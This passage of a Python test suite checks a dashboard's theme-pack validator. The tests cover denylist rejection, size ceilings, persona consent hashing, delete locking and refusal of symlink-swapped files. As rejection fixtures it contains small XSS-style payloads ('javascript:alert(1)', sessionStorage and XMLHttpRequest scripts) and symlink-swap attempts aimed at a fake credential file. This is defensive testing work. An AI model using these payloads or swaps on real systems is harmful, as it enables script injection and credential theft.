        assert (dst / "overlays" / "scanner.html").is_file()
        assert (dst / "topbar" / "dark.html").is_file()
        assert (dst / "audio" / "beep.mp3").is_file()
        assert (dst / "persona.md").is_file()


class TestContentDenylistBranches:
    """Denylist branches the earlier suite left unasserted."""

    def test_overrides_javascript_rejected(self) -> None:
        assert _validate_overrides_css("a { background: javascript:alert(1); }") is not None

    def test_overlay_sessionstorage_rejected(self) -> None:
        assert _validate_overlay_html("<script>sessionStorage.getItem('k')</script>", "x.html") is not None

    def test_overlay_xhr_rejected(self) -> None:
        assert _validate_overlay_html("<script>new XMLHttpRequest()</script>", "x.html") is not None


class TestDoSCeilings:
    """Per-level entry-count and total-byte ceilings (caps monkeypatched small
    so a normal theme trips them deterministically without giant fixtures)."""

    def test_entry_count_ceiling(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "_THEME_ENTRIES_BY_LEVEL", {0: 1, 1: 1, 2: 1})
        summary, err = _validate_theme_dir(_make_theme(tmp_path))
        assert summary is None
        assert err is not None and "too many files" in err

    def test_total_bytes_ceiling(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "_THEME_TOTAL_BYTES_BY_LEVEL", {0: 10, 1: 10, 2: 10})
        summary, err = _validate_theme_dir(_make_theme(tmp_path))
        assert summary is None
        assert err is not None and "too large" in err


class TestFullL2Fixture:
    """A full Level-2 pack built in a tmp dir. Sample/test packs
    live OUTSIDE the repo — nothing theme-bearing ships in the wheel — so
    this fixture carries persona + overlays + topbar + a font + an audio
    manifest to exercise the §3.1/§3.3 overlay/topbar/audio manifest
    declarations and the content-bound persona descriptor end to end."""

    def test_full_l2_pack_validates(self, tmp_path: Path) -> None:
        summary, err = _validate_theme_dir(_make_full_l2(tmp_path))
        assert err is None, err
        assert summary is not None
        assert summary["level"] == 2
        assert summary["slug"] == "fixture-l2"

    def test_pack_has_persona(self, tmp_path: Path) -> None:
        pack = _make_full_l2(tmp_path)
        assert (pack / "persona.md").is_file()

    def test_descriptor_exposes_persona_info(self, tmp_path: Path) -> None:
        # The descriptor must surface persona sha256 + text so the frontend can
        # gate user consent on the exact persona content (content-bound consent).
        import hashlib

        pack = _make_full_l2(tmp_path)
        manifest = json.loads((pack / "theme.json").read_text(encoding="utf-8"))
        desc = _theme_asset_descriptor(pack, manifest, manifest["level"])
        text = (pack / "persona.md").read_text(encoding="utf-8", errors="replace")
        assert desc.get("hasPersona") is True
        info = desc.get("personaInfo")
        assert isinstance(info, dict)
        assert info["sha256"] == hashlib.sha256(text.encode("utf-8")).hexdigest()
        assert info["chars"] == len(text)
        assert info["text"] == text

    @requires_symlinks
    def test_descriptor_rejects_symlinked_persona(self, tmp_path: Path) -> None:
        # TOCTOU symlink-swap: persona.md replaced by a symlink to a file outside
        # the theme dir must NOT be read. The nolink chokepoint (O_NOFOLLOW +
        # fd-path containment) fails closed, so personaInfo is not surfaced (no
        # consent key -> persona never injected), while hasPersona stays True.
        pack = _make_full_l2(tmp_path)
        outside = tmp_path / "secret.md"
        outside.write_text(_VALID_PERSONA + "\nSECRET LEAK\n", encoding="utf-8")
        (pack / "persona.md").unlink()
        (pack / "persona.md").symlink_to(outside)
        manifest = json.loads((pack / "theme.json").read_text(encoding="utf-8"))
        desc = _theme_asset_descriptor(pack, manifest, manifest["level"])
        assert desc.get("hasPersona") is True
        assert desc.get("personaInfo") is None

    def test_pack_has_manifest_decls(self, tmp_path: Path) -> None:
        # The fixture carries overlay/topbar/audio declarations so it exercises
        # the §3.1/§3.3 machinery end to end.
        pack = _make_full_l2(tmp_path)
        manifest = json.loads((pack / "theme.json").read_text(encoding="utf-8"))
        assert isinstance(manifest.get("overlays"), list) and manifest["overlays"]
        assert isinstance(manifest.get("topbar"), dict)
        assert (pack / "audio" / "manifest.json").is_file()


class TestDeleteLock:
    """DELETE of an installed theme dir must serialize against a concurrent
    reinstall by acquiring the same per-slug install lock before rmtree
    (Codex HIGH: unlocked delete raced the stage→swap in _do_install)."""

    def test_delete_blocks_while_install_lock_held(self, tmp_path, monkeypatch):
        import asyncio
        import types

        import kiro_crew.dashboard.theme_validate as tv_mod
        from kiro_crew.dashboard.handlers import themes as themes_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path)
        slug = "locktheme"
        dir_target = tv_mod._installed_theme_dir(slug)
        dir_target.mkdir(parents=True)
        (dir_target / "theme.json").write_text(
            '{"name": "Lock", "level": 0}', encoding="utf-8"
        )

        # No app claim (an internal caller): the owner gate for theme writes does
        # not judge it, so the delete reaches the lock under test.
        req = types.SimpleNamespace(method="DELETE", match_info={"slug": slug}, get=lambda *_: None)

        # Simulate an in-flight reinstall holding the per-slug lock.
        lock = themes_mod._theme_install_lock(slug)
        lock.acquire()
        try:
            # The handler dispatches rmtree into an executor that must first
            # acquire the held lock, so the await never completes → TimeoutError.
            with pytest.raises(asyncio.TimeoutError):
                asyncio.run(
                    asyncio.wait_for(themes_mod.api_theme_detail(req), timeout=1.0)
                )
            # Blocked, not raced: the directory is still intact.
            assert dir_target.is_dir()
        finally:
            lock.release()

        # Once the lock is free, the already-dispatched remove proceeds.
        wait_until(
            lambda: not dir_target.exists(),
            timeout=5.0,
            describe=lambda: f"{dir_target} still exists",
        )
        assert not dir_target.exists()


class TestServingReadNolink:
    """_resolve_theme_asset CHECKS the path but the route
    OPENED it later with a plain read — a swap-to-symlink in the window was
    followed (credential exfil via the asset endpoint). Serving reads now go
    through _read_theme_bytes_nolink (O_NOFOLLOW + containment)."""

    def _installed(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path)
        d = tv_mod._installed_theme_dir("mypack")
        (d / "overlays").mkdir(parents=True)
        (d / "overlays" / "fx.html").write_text("<html>ok</html>", encoding="utf-8")
        return d

    def test_regular_asset_served(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        from kiro_crew.dashboard.handlers.themes import _read_theme_bytes_nolink

        d = self._installed(tmp_path, monkeypatch)
        data = _read_theme_bytes_nolink("mypack", d / "overlays" / "fx.html")
        assert data == b"<html>ok</html>"

    def test_symlink_swapped_asset_refused(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from kiro_crew.dashboard.handlers.themes import _read_theme_bytes_nolink

        d = self._installed(tmp_path, monkeypatch)
        secret = tmp_path / "secret.txt"
        secret.write_text("AKIA-SECRET", encoding="utf-8")
        target = d / "overlays" / "fx.html"
        target.unlink()
        try:
            target.symlink_to(secret)
        except (OSError, NotImplementedError):
            pytest.skip("symlinks unsupported on this platform")
        # The swap happened AFTER resolution; the nolink read must refuse it.
        assert _read_theme_bytes_nolink("mypack", target) is None


class TestCssParserCorpus:
    """Shared-corpus guard for the two theme-CSS parsers.

    The install-time denylist (``_validate_overrides_css``) and the runtime
    positive-selector scoper (useTheme.tsx) implement different models BY
    DESIGN; this corpus pins each parser's verdict on identical inputs so any
    future drift fails a test rather than a user. The vitest twin
    (``website/src/test/themeCssCorpus.test.tsx``) asserts the ``runtimeKeeps``
    column against the SAME fixture file.
    """

    @staticmethod
    def _corpus():
        corpus_path = Path(__file__).resolve().parent / "fixtures" / "theme_css_corpus.json"
        return json.loads(corpus_path.read_text(encoding="utf-8"))["cases"]

    def test_install_verdicts_match_corpus(self) -> None:
        from kiro_crew.dashboard.theme_validate import _validate_overrides_css

        mismatches = []
        for case in self._corpus():
            err = _validate_overrides_css(case["css"], enforce_font_pins=True)
            accepted = err is None
            if accepted != case["installAccepts"]:
                mismatches.append(f"{case['name']}: expected installAccepts={case['installAccepts']}, got {accepted} (err={err})")
        assert not mismatches, "\n".join(mismatches)

    def test_corpus_covers_both_verdict_kinds(self) -> None:
        # Guard the corpus itself: it must keep exercising accepts AND rejects,
        # and at least one documented divergence (install-accepts, runtime-drops).
        cases = self._corpus()
        assert any(c["installAccepts"] for c in cases)
        assert any(not c["installAccepts"] for c in cases)
        assert any(c["installAccepts"] and not c["runtimeKeeps"] for c in cases)
